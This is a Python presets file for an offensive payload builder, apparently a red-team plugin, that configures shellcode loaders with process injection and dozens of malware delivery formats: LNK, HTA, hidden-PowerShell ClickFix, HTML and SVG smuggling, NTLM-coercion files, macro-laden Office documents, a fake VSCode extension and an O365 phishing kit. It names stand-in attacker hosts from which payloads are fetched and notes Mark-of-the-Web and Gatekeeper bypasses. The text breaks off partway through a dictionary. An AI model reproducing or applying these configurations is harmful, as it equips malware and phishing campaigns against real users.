"""Build-parameter presets for the erebus_wrapper initial-access payload type.

Every parameter name and every ChooseOne value here is copied VERBATIM from
``erebus_wrapper/erebus/builder.py`` (the wrapper's 210 BuildParameter
definitions). The validation suite in ``tests/`` asserts this against the
builder source, so a rename in the wrapper must be mirrored here.

v1 preset keys: 'iso', 'msi', 'lnk', 'onenote', 'chm', 'maldoc',
'html_smuggling', 'qr'.

v2 preset keys (Phase 2): 'full_matrix', 'phishing_kit'.

v3 (Phase 3, full format matrix): one preset per trigger across all three
operating systems plus the MalDoc format family:

- Bare lowercase names are Windows triggers ('0.9 Trigger Type'): lnk, bat,
  msi, msc, html, clickfix, hta, url, js, chm, svg, html_encrypted,
  html_geofenced, searchms, udl, qr, appdomain, vscode, onenote, cmstp,
  regsvr32, xsl, installutil.
- Linux triggers are 'linux_'-prefixed ('0.9-L Linux Trigger Type'):
  linux_bash, linux_desktop, linux_html, linux_qr.
- macOS triggers are 'mac_'-prefixed ('0.9-M macOS Trigger Type'):
  mac_command, mac_applescript, mac_pkg, mac_appbundle,
  mac_appbundle_adhoc, mac_dmg, mac_html, mac_qr.
- MalDoc family ('0.8 Output Extension Source': 'MalDoc'): maldoc (xlsm),
  maldoc_xlsx, maldoc_xlam, maldoc_docm, maldoc_doc, maldoc_pptm,
  maldoc_ppam, maldoc_remote_template, vba_module, maldoc_matrix.
- Back-compat: 'iso' stays the classic LNK + ISO container composite,
  'html_smuggling' aliases the 'html' preset, 'full_matrix' and
  'phishing_kit' keep their Phase 2 semantics.

Every Windows preset carries the Windows shellcode-loader chain
('0.0 Main Payload Type' = Loader, '0.1 Loader Type' = Shellcode Loader,
'0.2a Loader Architecture' = x64) plus its trigger choice and the
trigger's non-file build params at the builder's own default_value.
Linux/macOS presets pin the matching loader chain at builder defaults
instead. The target OS is no longer a preset parameter: Mythic v4
selects it natively in the payload creation dialog, and on the eventing
path it flows from the inner payload via the createPayload
payloadDefinition's selected_os.

CONTAINERS maps lowercase aliases to '3.0 Container Type' overlays (one
per builder choice) and OUTER_TRANSPORT maps aliases to '3.0T Outer
Transport' choices; formats entries may layer them via the 'container'
and 'outer_transport' keys (see eventing.py).

Only parameters that need no operator file upload are included. Upload-style
params ('0.9b Excel Source File', '0.9y VSCode Custom Icon', cert files,
decoy files, ...) are deliberately absent and documented in PRESET_NOTES as
entry-override territory.
"""

from __future__ import annotations

# ---------------------------------------------------------------------------
# Base chains. Values are the builder's own defaults so a preset build
# behaves exactly like a default GUI build of the same chain.
# ---------------------------------------------------------------------------

_WINDOWS_LOADER_CHAIN = {
    "0.0 Main Payload Type": "Loader",
    "0.1 Loader Type": "Shellcode Loader",
    "0.2a Loader Architecture": "x64",
    "0.2 Loader Format": "exe",
    "0.3 Loader Build Configuration": "release",
    "0.4 Shellcode Loader - Injection Type": "3",
    "0.5 Shellcode Loader - Target Process": r"C:\Windows\System32\notepad.exe",
    "0.8 Output Extension Source": "Trigger",
    "0.13 Decoy File Inclusion": False,  # the one explicitly required=True param
    # Obfuscation pipeline (builder defaults)
    "2.0 Compression Type": "NONE",
    "2.1 Encryption Type": "RC4",
    "2.2 Encryption Key": "NONE",
    "2.3 Encoding Type": "NONE",
    # Trigger binary/command defaults (builder defaults); reused by several
    # trigger types (LNK/BAT/HTA/JS/CHM/OneNote) with different semantics.
    "0.9a Trigger Binary": r"C:\Windows\System32\conhost.exe",
    "0.9b Trigger Command": "--headless cmd.exe /Q /c erebus.exe | decoy.pdf",
    # Container defaults (per preset overrides below)
    "3.0 Container Type": "Zip",
    "3.1 Compression Level": "9",
}

# Linux base chain: the Linux loader params at builder defaults. The OS
# itself comes from native v4 selection (payload creation dialog / the
# inner payload's selected_os on the eventing path), not from a chain
# parameter. Windows-only params (obfuscation pipeline, containers,
# output extension source) are left to the builder defaults.
_LINUX_CHAIN = {
    "0.0 Main Payload Type": "Loader",
    "0.1-L Linux Loader Type": "ELF",
    "0.2a-L Linux Architecture": "x86_64",
    "0.3-L Linux Build Configuration": "release",
    "0.4-L Linux Injection Type": "2",
    "0.13 Decoy File Inclusion": False,  # required=True in the builder
}

# macOS base chain: the macOS loader params at builder defaults. The OS
# itself comes from native v4 selection, not from a chain parameter.
_MACOS_CHAIN = {
    "0.0 Main Payload Type": "Loader",
    "0.1-M macOS Loader Type": "MachO",
    "0.2a-M macOS Architecture": "x86_64",
    "0.3-M macOS Build Configuration": "release",
    "0.4-M macOS Injection Type": "1",
    "0.13 Decoy File Inclusion": False,  # required=True in the builder
}


def _preset(**overrides):
    params = dict(_WINDOWS_LOADER_CHAIN)
    params.update(overrides)
    return params


def _linux_preset(**overrides):
    params = dict(_LINUX_CHAIN)
    params.update(overrides)
    return params


def _macos_preset(**overrides):
    params = dict(_MACOS_CHAIN)
    params.update(overrides)
    return params


PRESETS = {
    # -----------------------------------------------------------------
    # Windows trigger presets ('0.9 Trigger Type'). Extra params are each
    # trigger's own non-file build params at builder defaults; File-typed
    # params (custom icons, source documents) are excluded everywhere.
    # -----------------------------------------------------------------
    # Bare LNK trigger (invoice.pdf.lnk) inside the default Zip container.
    "lnk": _preset(
        **{
            "0.9 Trigger Type": "LNK",
            "0.9n LNK Icon": "pdf",
            "0.9o LNK Argument Pad": "260",
        }
    ),
    # Batch file running the loader via the trigger binary/command defaults.
    "bat": _preset(
        **{
            "0.9 Trigger Type": "BAT",
        }
    ),
    # Self-extracting MSI trigger (drops + runs the loader) inside the
    # default Zip container. Legacy v1 key, unchanged semantics.
    "msi": _preset(
        **{
            "0.9 Trigger Type": "MSI",
        }
    ),
    # MSC console (documents.msc) executing via the MMC shim.
    "msc": _preset(
        **{
            "0.9 Trigger Type": "MSC",
        }
    ),
    # Base64 HTML-smuggling page (document.html) embedding the loader.
    "html": _preset(
        **{
            "0.9 Trigger Type": "HTML",
        }
    ),
    # ClickFix: HTML page whose fake CAPTCHA runs '0.9c ClickFix Command'.
    "clickfix": _preset(
        **{
            "0.9 Trigger Type": "ClickFix",
            "0.9c ClickFix Command": "powershell -w hidden -ep bypass -c ",
        }
    ),
    # HTA application (setup.hta) executing the trigger command.
    "hta": _preset(
        **{
            "0.9 Trigger Type": "HTA",
        }
    ),
    # URL shortcut (document.url) fetching the loader from '0.9d URL Target'.
    "url": _preset(
        **{
            "0.9 Trigger Type": "URL",
            "0.9d URL Target": "file://ATTACKER_IP/share/payload.exe",
        }
    ),
    # JScript dropper (update.js).
    "js": _preset(
        **{
            "0.9 Trigger Type": "JS",
        }
    ),
    # Compiled HTML Help (CHM) trigger executing via the trigger binary/args.
    "chm": _preset(
        **{
            "0.9 Trigger Type": "CHM",
        }
    ),
    # SVG-smuggling page (document.svg) with the loader stashed inside.
    "svg": _preset(
        **{
            "0.9 Trigger Type": "SVG",
        }
    ),
    # Password-encrypted HTML smuggling: the password ships at the builder
    # default 'Passw0rd!'; override it per formats entry (see PRESET_NOTES).
    "html_encrypted": _preset(
        **{
            "0.9 Trigger Type": "HTML-Encrypted",
            "0.9e HTML Password": "Passw0rd!",
        }
    ),
    # Geofenced HTML smuggling: only the '0.9f Allowed Countries' load the
    # payload, everyone else gets '0.9g Geofence Fallback URL'.
    "html_geofenced": _preset(
        **{
            "0.9 Trigger Type": "HTML-Geofenced",
            "0.9f Allowed Countries": "US,GB,CA,AU,DE,FR",
            "0.9g Geofence Fallback URL": "https://www.microsoft.com",
        }
    ),
    # search-ms WebDAV trigger: HTML page redirecting into a WebDAV share
    # ('0.9h WebDAV Host' / '0.9i WebDAV Share' host the loader).
    "searchms": _preset(
        **{
            "0.9 Trigger Type": "SearchMS",
            "0.9h WebDAV Host": "dav.attacker.com",
            "0.9i WebDAV Share": "share",
        }
    ),
    # UDL Net-NTLM coercion file (database.udl) pointing the auth responder
    # at '0.9j UDL Attacker Host'.
    "udl": _preset(
        **{
            "0.9 Trigger Type": "UDL",
            "0.9j UDL Attacker Host": "attacker.com",
        }
    ),
    # QR-code trigger: generates an HTML page whose QR encodes '0.9k QR Code
    # URL'. The builder default URL is a Microsoft login placeholder - the
    # operator MUST override it (see PRESET_NOTES).
    "qr": _preset(
        **{
            "0.9 Trigger Type": "QR",
            "0.9k QR Code URL": "https://login.microsoftonline.com/",
        }
    ),
    # .exe.config AppDomain Manager injection. '0.9m AppDomain Remote URL'
    # defaults to empty = local side-by-side DLL mode; a remote URL requires
    # strong-name signing.
    "appdomain": _preset(
        **{
            "0.9 Trigger Type": "AppDomain",
            "0.9l AppDomain Target EXE": "AddInProcess64",
            "0.9m AppDomain Remote URL": "",
        }
    ),
    # Fake VSCode extension (.vsix) running the loader via extension.js.
    # '0.9w'/'0.9x' ship the builder defaults (ms-python branding).
    # '0.9y VSCode Custom Icon' is a File param and stays override territory.
    "vscode": _preset(
        **{
            "0.9 Trigger Type": "VSCode",
            "0.9w VSCode Fake Name": "vscode-python-tools",
            "0.9x VSCode Publisher": "ms-python",
        }
    ),
    # OneNote trigger (deferred build; see PRESET_NOTES). The wrapper reuses
    # '0.9a Trigger Binary' as the attachment name and '0.9b Trigger Command'
    # as the note title, so give them attachment-style values here.
    "onenote": _preset(
        **{
            "0.9 Trigger Type": "OneNote",
            "0.9a Trigger Binary": "Invoice.exe",
            "0.9b Trigger Command": "Invoice",
        }
    ),
    # CMSTP .inf (SystemUpdate.inf) proxy-execution trigger.
    "cmstp": _preset(
        **{
            "0.9 Trigger Type": "CMSTP",
        }
    ),
    # Regsvr32 .sct (update.sct) scriptlet proxy-execution trigger.
    "regsvr32": _preset(
        **{
            "0.9 Trigger Type": "Regsvr32",
        }
    ),
    # XSL transform (transform.xsl) script processing trigger.
    "xsl": _preset(
        **{
            "0.9 Trigger Type": "XSL",
        }
    ),
    # InstallUtil .NET installer abuse (deferred build: emits a helper .bat
    # that compiles setup.exe with csc on a Windows host).
    "installutil": _preset(
        **{
            "0.9 Trigger Type": "InstallUtil",
        }
    ),

    # -----------------------------------------------------------------
    # Linux trigger presets ('0.9-L Linux Trigger Type').
    # -----------------------------------------------------------------
    "linux_bash": _linux_preset(
        **{
            "0.9-L Linux Trigger Type": "Bash",
        }
    ),
    "linux_desktop": _linux_preset(
        **{
            "0.9-L Linux Trigger Type": "Desktop",
        }
    ),
    "linux_html": _linux_preset(
        **{
            "0.9-L Linux Trigger Type": "HTML",
        }
    ),
    "linux_qr": _linux_preset(
        **{
            "0.9-L Linux Trigger Type": "QR",
        }
    ),

    # -----------------------------------------------------------------
    # macOS trigger presets ('0.9-M macOS Trigger Type').
    # -----------------------------------------------------------------
    "mac_command": _macos_preset(
        **{
            "0.9-M macOS Trigger Type": "Command",
        }
    ),
    "mac_applescript": _macos_preset(
        **{
            "0.9-M macOS Trigger Type": "AppleScript",
        }
    ),
    "mac_pkg": _macos_preset(
        **{
            "0.9-M macOS Trigger Type": "PKG",
        }
    ),
    "mac_appbundle": _macos_preset(
        **{
            "0.9-M macOS Trigger Type": "AppBundle",
        }
    ),
    "mac_appbundle_adhoc": _macos_preset(
        **{
            "0.9-M macOS Trigger Type": "AppBundle-AdHoc",
        }
    ),
    "mac_dmg": _macos_preset(
        **{
            "0.9-M macOS Trigger Type": "DMG",
        }
    ),
    "mac_html": _macos_preset(
        **{
            "0.9-M macOS Trigger Type": "HTML",
        }
    ),
    "mac_qr": _macos_preset(
        **{
            "0.9-M macOS Trigger Type": "QR",
        }
    ),

    # -----------------------------------------------------------------
    # MalDoc family ('0.8 Output Extension Source': 'MalDoc'; trigger
    # generation is skipped, so the base '0.9 Trigger Type' stays at the
    # builder default). All params are the builder defaults; the format
    # varies through '0.9p MalDoc Output Format'.
    # -----------------------------------------------------------------
    # VBA-laden xlsm created from scratch (no Excel source upload).
    # Legacy v1 key, unchanged semantics ('0.9 Trigger Type' stays at the
    # builder default 'BAT'; it is unused with Output Extension=MalDoc).
    "maldoc": _preset(
        **{
            "0.8 Output Extension Source": "MalDoc",
            "0.9 Trigger Type": "BAT",
            "0.9 Create MalDoc": "Create/Backdoor Document",
            "0.9a MalDoc Type": "Create New",
            "0.9c VBA Execution Trigger": "AutoOpen",
            "0.9d Excel Document Name": "Invoice",
            "0.9e Obfuscate VBA": True,
            "0.9f MalDoc Injection Type": "Command Execution",
            "0.9p MalDoc Output Format": "xlsm",
        }
    ),
    "maldoc_xlsx": _preset(
        **{
            "0.8 Output Extension Source": "MalDoc",
            "0.9 Trigger Type": "BAT",
            "0.9 Create MalDoc": "Create/Backdoor Document",
            "0.9a MalDoc Type": "Create New",
            "0.9c VBA Execution Trigger": "AutoOpen",
            "0.9d Excel Document Name": "Invoice",
            "0.9e Obfuscate VBA": True,
            "0.9f MalDoc Injection Type": "Command Execution",
            "0.9p MalDoc Output Format": "xlsx",
        }
    ),
    "maldoc_xlam": _preset(
        **{
            "0.8 Output Extension Source": "MalDoc",
            "0.9 Trigger Type": "BAT",
            "0.9 Create MalDoc": "Create/Backdoor Document",
            "0.9a MalDoc Type": "Create New",
            "0.9c VBA Execution Trigger": "AutoOpen",
            "0.9d Excel Document Name": "Invoice",
            "0.9e Obfuscate VBA": True,
            "0.9f MalDoc Injection Type": "Command Execution",
            "0.9p MalDoc Output Format": "xlam",
        }
    ),
    "maldoc_docm": _preset(
        **{
            "0.8 Output Extension Source": "MalDoc",
            "0.9 Trigger Type": "BAT",
            "0.9 Create MalDoc": "Create/Backdoor Document",
            "0.9a MalDoc Type": "Create New",
            "0.9c VBA Execution Trigger": "AutoOpen",
            "0.9d Excel Document Name": "Invoice",
            "0.9e Obfuscate VBA": True,
            "0.9f MalDoc Injection Type": "Command Execution",
            "0.9p MalDoc Output Format": "docm",
        }
    ),
    "maldoc_doc": _preset(
        **{
            "0.8 Output Extension Source": "MalDoc",
            "0.9 Trigger Type": "BAT",
            "0.9 Create MalDoc": "Create/Backdoor Document",
            "0.9a MalDoc Type": "Create New",
            "0.9c VBA Execution Trigger": "AutoOpen",
            "0.9d Excel Document Name": "Invoice",
            "0.9e Obfuscate VBA": True,
            "0.9f MalDoc Injection Type": "Command Execution",
            "0.9p MalDoc Output Format": "doc",
        }
    ),
    "maldoc_pptm": _preset(
        **{
            "0.8 Output Extension Source": "MalDoc",
            "0.9 Trigger Type": "BAT",
            "0.9 Create MalDoc": "Create/Backdoor Document",
            "0.9a MalDoc Type": "Create New",
            "0.9c VBA Execution Trigger": "AutoOpen",
            "0.9d Excel Document Name": "Invoice",
            "0.9e Obfuscate VBA": True,
            "0.9f MalDoc Injection Type": "Command Execution",
            "0.9p MalDoc Output Format": "pptm",
        }
    ),
    "maldoc_ppam": _preset(
        **{
            "0.8 Output Extension Source": "MalDoc",
            "0.9 Trigger Type": "BAT",
            "0.9 Create MalDoc": "Create/Backdoor Document",
            "0.9a MalDoc Type": "Create New",
            "0.9c VBA Execution Trigger": "AutoOpen",
            "0.9d Excel Document Name": "Invoice",
            "0.9e Obfuscate VBA": True,
            "0.9f MalDoc Injection Type": "Command Execution",
            "0.9p MalDoc Output Format": "ppam",
        }
    ),
    # docx with a remote DOTM template reference: the document pulls its VBA
    # from '0.9q DOTM Remote URL' at open time.
    "maldoc_remote_template": _preset(
        **{
            "0.8 Output Extension Source": "MalDoc",
            "0.9 Trigger Type": "BAT",
            "0.9 Create MalDoc": "Create/Backdoor Document",
            "0.9a MalDoc Type": "Create New",
            "0.9c VBA Execution Trigger": "AutoOpen",
            "0.9d Excel Document Name": "Invoice",
            "0.9e Obfuscate VBA": True,
            "0.9f MalDoc Injection Type": "Command Execution",
            "0.9p MalDoc Output Format": "docx-remote-template",
            "0.9q DOTM Remote URL": "https://attacker.com/template.dotm",
        }
    ),
    # VBA Module Only: build just the weaponized .bas module, no host
    # document (paste it into any macro-enabled Office file yourself).
    "vba_module": _preset(
        **{
            "0.8 Output Extension Source": "MalDoc",
            "0.9 Trigger Type": "BAT",
            "0.9 Create MalDoc": "VBA Module Only",
        }
    ),
    # Build Matrix: compile every loader x trigger x format variant from
    # '0.9r'/'0.9s'/'0.9t' into one zip ('0.9u Matrix Zip Output' True).
    "maldoc_matrix": _preset(
        **{
            "0.8 Output Extension Source": "MalDoc",
            "0.9 Trigger Type": "BAT",
            "0.9 Create MalDoc": "Build Matrix",
            "0.9r Matrix Loaders": "createthread,enumlocales,queueuserapc,process_hollowing",
            "0.9s Matrix Triggers": "AutoOpen,OnClose,OnSave",
            "0.9t Matrix Formats": "xlsm,xlam,docm,pptm,ppam",
            "0.9u Matrix Zip Output": True,
        }
    ),

    # -----------------------------------------------------------------
    # Special / legacy composite presets (back-compat, unchanged).
    # -----------------------------------------------------------------
    # Classic ISO/LNK chain: mounted ISO containing a PDF-lookalike LNK
    # (Mark-of-the-Web bypass). 'ISO' is a container, not a trigger type.
    "iso": _preset(
        **{
            "0.9 Trigger Type": "LNK",
            "0.9n LNK Icon": "pdf",
            "0.9o LNK Argument Pad": "260",
            "3.0 Container Type": "ISO",
            "4.0 ISO Volume ID": "EREBUS",
        }
    ),
    # full_matrix: '0.0g Build All Configurations' compiles every trigger
    # x container variant into one master erebus_all_configs.zip. Normal
    # trigger/container selections are ignored, so no '0.9 Trigger Type' is
    # needed (and none is set).
    "full_matrix": _preset(
        **{
            "0.0g Build All Configurations": True,
        }
    ),
    # phishing_kit: HTML smuggling artifact + the redirector config,
    # decoy document, and phishing page generators all enabled, config params
    # at their builder defaults. Placeholder defaults (example.com / acme.com /
    # Acme Corporation) are operator overrides; see PRESET_NOTES.
    "phishing_kit": _preset(
        **{
            "0.9 Trigger Type": "HTML",
            "7.0 Generate Redirector Configs": True,
            "7.1 Redirector Team Server URL": "https://10.0.0.5:8443",
            "7.2 Redirector Public Domain": "cdn.example.com",
            "7.3 Redirector Decoy URL": "https://www.microsoft.com/en-us/",
            "8.0 Generate Decoy Document": True,
            "8.1 Decoy Template": "invoice",
            "8.2 Decoy Company Name": "Acme Corporation",
            "8.3 Decoy Recipient": "Valued Employee",
            "8.4 Decoy Format": "docx",
            "9.0 Generate Phishing Page": True,
            "9.1 Phishing Template": "o365",
            "9.2 Phishing Org Name": "Acme Corporation",
            "9.3 Phishing Domain": "acme.com",
            "9.4 Phishing Redirect URL": "https://www.office.com",
            "9.5 GoPhish Webhook": "",
        }
    ),
}

# Back-compat alias: v1's html_smuggling is exactly the plain HTML trigger.
PRESETS["html_smuggling"] = dict(PRESETS["html"])

# ---------------------------------------------------------------------------
# Container overlays. One alias per '3.0 Container Type' choice, each
# carrying that container's non-file params at builder defaults. A formats
# entry layers these over its preset via the 'container' key (eventing.py);
# the preset's own '3.0 Container Type' default loses to the overlay, and
# global OVERRIDES / entry overrides still beat both. File-typed params
# ('4.2 ISO Backdoor File', '5.4 MSI Backdoor File', '3.E6a/b') are excluded
# and stay entry-override territory.
# ---------------------------------------------------------------------------
CONTAINERS = {
    # Mounted ISO image with an LNK autorun chain.
    "iso": {
        "3.0 Container Type": "ISO",
        "4.0 ISO Volume ID": "EREBUS",
        "4.1 ISO enable Autorun": False,
    },
    # 7-Zip archive (optionally password protected).
    "7z": {
        "3.0 Container Type": "7z",
        "3.1 Compression Level": "9",
        "3.2 Archive Password": "",
    },
    # Plain Zip container (the Windows chain default).
    "zip": {
        "3.0 Container Type": "Zip",
        "3.1 Compression Level": "9",
        "3.2 Archive Password": "",
    },
    # Container-MSI: installer wrapper around the loader.
    "msi": {
        "3.0 Container Type": "MSI",
        "5.0 MSI Product Name": "System Updater",
        "5.1 MSI Manufacturer": "Microsoft Corporation",
        "5.2 MSI Install Scope": "User",
        "5.3 Enable MSI Backdoor": False,
        "5.5 MSI Attack Type": "execute",
        "5.6 MSI Entry Point": "",
        "5.7 MSI Command Arguments": "",
        "5.8 MSI Execution Condition": "NOT REMOVE",
        "5.9 MSI Custom Action Name": "",
    },
    # Electron app-image packaging the loader as an entry file.
    "electron": {
        "3.0 Container Type": "Electron",
        "3.E3 Electron Architecture": "x64",
        "3.E4 Electron Entry Format": "exe",
    },
    # VHD disk image transport.
    "vhd": {
        "3.0 Container Type": "VHD",
    },
    # MSIX/AppInstaller package.
    "appinstaller": {
        "3.0 Container Type": "AppInstaller",
        "3.AI0 MSIX Hosting URL": "https://ATTACKER_HOST/update/app.msix",
        "3.AI1 MSIX Package Name": "Microsoft.WindowsUpdate",
        "3.AI2 MSIX Display Name": "Windows Update Assistant",
    },
}

# Outer transport aliases for '3.0T Outer Transport'. There is deliberately
# no 'none' key: omitting the outer_transport entry key means no outer
# transport (the builder default 'None').
OUTER_TRANSPORT = {
    "iso": "ISO",
    "vhd": "VHD",
    "zip": "ZIP",
    "7z": "7z",
}

# Default artifact filename per preset (used for the createPayload
# 'filename' field when a formats entry does not carry its own). Extensions
# match the trigger's real output in the wrapper's trigger plugins (LNK
# .lnk, BAT .bat, MSI .msi, MSC .msc, HTML .html, HTA .hta, URL .url,
# JS .js, CHM .chm, SVG .svg, SearchMS .search-ms, UDL .udl, QR .png,
# AppDomain .config, VSCode .vsix, OneNote .one, CMSTP .inf,
# Regsvr32 .sct, XSL .xsl, InstallUtil .exe, Bash .sh, Desktop .desktop,
# Command .command, AppleScript .scpt, PKG .pkg, AppBundle .app.zip,
# DMG .dmg, the maldoc formats, and the VBA module .bas).
PRESET_FILENAMES = {
    # Legacy keys keep their v1/v2 filenames.
    "iso": "payload.iso",
    "msi": "installer.zip",
    "lnk": "invoice.zip",
    "onenote": "onenote.zip",
    "chm": "document.zip",
    "maldoc": "maldoc.zip",
    "html_smuggling": "document.zip",
    "qr": "verify.zip",
    "full_matrix": "erebus_all_configs.zip",
    "phishing_kit": "phishing_kit.zip",
    # Windows triggers.
    "bat": "erebus.bat",
    "msc": "documents.msc",
    "html": "document.html",
    "clickfix": "clickfix.html",
    "hta": "setup.hta",
    "url": "document.url",
    "js": "update.js",
    "svg": "document.svg",
    "html_encrypted": "document.html",
    "html_geofenced": "document.html",
    "searchms": "documents.search-ms",
    "udl": "database.udl",
    "appdomain": "erebus.exe.config",
    "vscode": "installer.vsix",
    "cmstp": "SystemUpdate.inf",
    "regsvr32": "update.sct",
    "xsl": "transform.xsl",
    "installutil": "setup.exe",
    # Linux triggers.
    "linux_bash": "update.sh",
    "linux_desktop": "document.desktop",
    "linux_html": "document.html",
    "linux_qr": "verify.png",
    # macOS triggers.
    "mac_command": "setup.command",
    "mac_applescript": "update.scpt",
    "mac_pkg": "SystemUpdate.pkg",
    "mac_appbundle": "Install.app.zip",
    "mac_appbundle_adhoc": "InstallAdHoc.app.zip",
    "mac_dmg": "Install.dmg",
    "mac_html": "document.html",
    "mac_qr": "verify.png",
    # MalDoc family.
    "maldoc_xlsx": "Invoice.xlsx",
    "maldoc_xlam": "Invoice.xlam",
    "maldoc_docm": "Invoice.docm",
    "maldoc_doc": "Invoice.doc",
    "maldoc_pptm": "Invoice.pptm",
    "maldoc_ppam": "Invoice.ppam",
    "maldoc_remote_template": "Invoice.docx",
    "vba_module": "erebus_vba.bas",
    "maldoc_matrix": "maldoc_matrix.zip",
}

# Operator-facing notes: things a preset cannot default safely and that
# must be supplied per formats entry, e.g.
#   {"preset": "qr", "overrides": {"0.9k QR Code URL": "https://host/p.zip"}}
# or, for container overlays,
#   {"preset": "hta", "container": "iso", "outer_transport": "vhd"}
PRESET_NOTES = {
    "iso": (
        "No ISO trigger exists in the wrapper - ISO is a container "
        "('3.0 Container Type': 'ISO'). This preset pairs it with an LNK "
        "trigger + 'pdf' icon, the classic ISO/LNK chain. Override "
        "'4.0 ISO Volume ID' for a themed volume name."
    ),
    "msi": (
        "'MSI' trigger yields a self-extracting MSI inside the default Zip "
        "container. For a bare installer artifact override '3.0 Container "
        "Type' to 'MSI' (container-MSI uses '5.0 MSI Product Name', "
        "'5.1 MSI Manufacturer', '5.2 MSI Install Scope') or wrap it via "
        "'3.0T Outer Transport' ISO/VHD for a MOTW-bypass chain."
    ),
    "lnk": (
        "'0.9n LNK Icon' uses the wrapper's named built-in icons "
        "(pdf/word/excel/...). A custom icon requires the '0.9y VSCode "
        "Custom Icon'-style file upload path and is override territory."
    ),
    "bat": (
        "Runs the loader through the base chain's '0.9a Trigger Binary' / "
        "'0.9b Trigger Command' defaults (conhost.exe hosting a headless "
        "cmd.exe). Adjust per engagement via entry overrides."
    ),
    "msc": (
        "documents.msc opens through the MMC shim; the artifact carries the "
        "loader as its console task binary."
    ),
    "html": (
        "Plain 'HTML' is base64 HTML smuggling (document.html). Encrypted / "
        "geofenced / ClickFix variants exist as separate presets "
        "('html_encrypted', 'html_geofenced', 'clickfix')."
    ),
    "clickfix": (
        "'0.9c ClickFix Command' ships the builder default (a hidden "
        "PowerShell one-liner with no payload). Point it at the hosted "
        "loader/stager URL per formats entry."
    ),
    "hta": (
        "setup.hta executes the base chain's '0.9a Trigger Binary' / "
        "'0.9b Trigger Command' defaults; adjust per engagement."
    ),
    "url": (
        "'0.9d URL Target' ships the builder placeholder "
        "'file://ATTACKER_IP/share/payload.exe'. Host the loader yourself "
        "and override it per formats entry."
    ),
    "js": (
        "update.js drops and runs the loader via the trigger binary/"
        "command defaults; adjust per engagement."
    ),
    "chm": (
        "The CHM trigger is deferred: the artifact embeds '0.9a Trigger "
        "Binary' + '0.9b Trigger Command' as the executed command and the "
        "CHM project needs the HTML Help Workshop on the build host. "
        "Adjust both per engagement."
    ),
    "svg": (
        "document.svg smuggles the loader inside the SVG markup; opening it "
        "in a browser drops and executes the payload."
    ),
    "html_encrypted": (
        "'0.9e HTML Password' ships the builder default 'Passw0rd!' - "
        "override it per formats entry or the page is decryptable by anyone "
        "who reads the source."
    ),
    "html_geofenced": (
        "'0.9f Allowed Countries' (builder default US,GB,CA,AU,DE,FR) "
        "gates execution; '0.9g Geofence Fallback URL' redirects everyone "
        "else. Tune both per engagement geography."
    ),
    "searchms": (
        "The search-ms trigger redirects into a WebDAV share: '0.9h WebDAV "
        "Host' / '0.9i WebDAV Share' ship builder placeholders "
        "(dav.attacker.com / share). Host the loader on your own WebDAV "
        "share and override both per formats entry."
    ),
    "udl": (
        "database.udl coerces Net-NTLM auth to '0.9j UDL Attacker Host' "
        "(builder placeholder attacker.com). Point it at your responder "
        "relay per formats entry."
    ),
    "qr": (
        "'0.9k QR Code URL' is the URL the QR encodes; the builder default "
        "is a Microsoft login placeholder. Host the smuggled artifact "
        "yourself and override it per formats entry. QR generation only "
        "produces the QR/HTML page (verify.html) - hosting is the "
        "operator's job."
    ),
    "appdomain": (
        "'0.9m AppDomain Remote URL' defaults to empty (local side-by-side "
        "DLL mode). A remote URL turns the .exe.config into a downloader "
        "but requires a strong-named DLL."
    ),
    "vscode": (
        "'0.9w VSCode Fake Name' / '0.9x VSCode Publisher' ship the builder "
        "defaults (vscode-python-tools / ms-python). Rebrand per engagement "
        "via entry overrides; a custom icon needs the '0.9y VSCode Custom "
        "Icon' File upload and is override territory."
    ),
    "onenote": (
        "The OneNote trigger is deferred: the artifact is a ZIP containing "
        "build_onenote.bat - run it on a Windows host with OneNote installed "
        "to produce document.one. '0.9a Trigger Binary'/'0.9b Trigger "
        "Command' are reused as the attachment name / note title."
    ),
    "cmstp": (
        "SystemUpdate.inf executes through cmstp.exe; the loader rides "
        "along as the INF's setup binary."
    ),
    "regsvr32": (
        "update.sct executes through regsvr32.exe scriptlet COM "
        "registration; the trigger command defaults still apply."
    ),
    "xsl": (
        "transform.xsl executes through msxml script processing "
        "(wscript msxml3.dll XSL)."
    ),
    "installutil": (
        "The InstallUtil trigger is deferred: the artifact contains a "
        "build_installutil.bat helper - run it on a Windows host with the "
        ".NET Framework to compile setup.exe, then execute via "
        "InstallUtil.exe /U."
    ),
    "linux_bash": (
        "update.sh runs the Linux ELF loader ('0.1-L Linux Loader Type': "
        "'ELF' at builder defaults). Loader-chain variation (Shared Object, "
        "aarch64) is entry-override territory."
    ),
    "linux_desktop": (
        "document.desktop launches the loader from a double-clicked "
        "freedesktop entry."
    ),
    "linux_html": (
        "Linux HTML smuggling page carrying the ELF loader."
    ),
    "linux_qr": (
        "Linux QR trigger; same '0.9k QR Code URL' placeholder caveat as "
        "the Windows qr preset - override the encoded URL per formats entry."
    ),
    "mac_command": (
        "setup.command is a double-clickable shell command stub for the "
        "MachO loader ('0.1-M macOS Loader Type': 'MachO' at builder "
        "defaults)."
    ),
    "mac_applescript": (
        "update.scpt runs the loader through an AppleScript applet; Gatekeeper "
        "treats it as a script, so pair it with a container/transport that "
        "keeps the quarantine attribute off."
    ),
    "mac_pkg": (
        "SystemUpdate.pkg wraps the loader in a plain installer package; "
        "codesigning ('6.1 Codesign Type') is override territory."
    ),
    "mac_appbundle": (
        "Unsigned .app bundle delivered inside a ZIP (per-file quarantine "
        "does not propagate on extraction)."
    ),
    "mac_appbundle_adhoc": (
        "Ad-hoc signed .app bundle; passes the LaunchServices structure "
        "check without a real identity."
    ),
    "mac_dmg": (
        "Install.dmg is a deferred build helper: build_dmg.sh must run on a "
        "macOS host to produce the disk image."
    ),
    "mac_html": (
        "macOS HTML smuggling page carrying the MachO loader."
    ),
    "mac_qr": (
        "macOS QR trigger; same '0.9k QR Code URL' placeholder caveat as the "
        "qr preset."
    ),
    "maldoc": (
        "Uses '0.9a MalDoc Type': 'Create New', so no '0.9b Excel Source "
        "File' upload is needed (that File param only applies to 'Backdoor "
        "Existing'). Building xlsm/xlam requires openpyxl inside the "
        "container; a missing dependency surfaces as a per-entry build "
        "error. '0.9q DOTM Remote URL' is only used by the "
        "'docx-remote-template' format."
    ),
    "maldoc_xlsx": (
        "xlsm-family semantics with '0.9p MalDoc Output Format': 'xlsx'; "
        "needs openpyxl on the build host. Same 'Create New' / no-upload "
        "caveats as the maldoc preset."
    ),
    "maldoc_xlam": (
        "'xlam' add-in format; needs openpyxl on the build host. Same "
        "'Create New' / no-upload caveats as the maldoc preset."
    ),
    "maldoc_docm": (
        "'docm' Word format; the VBA module rides in the document project. "
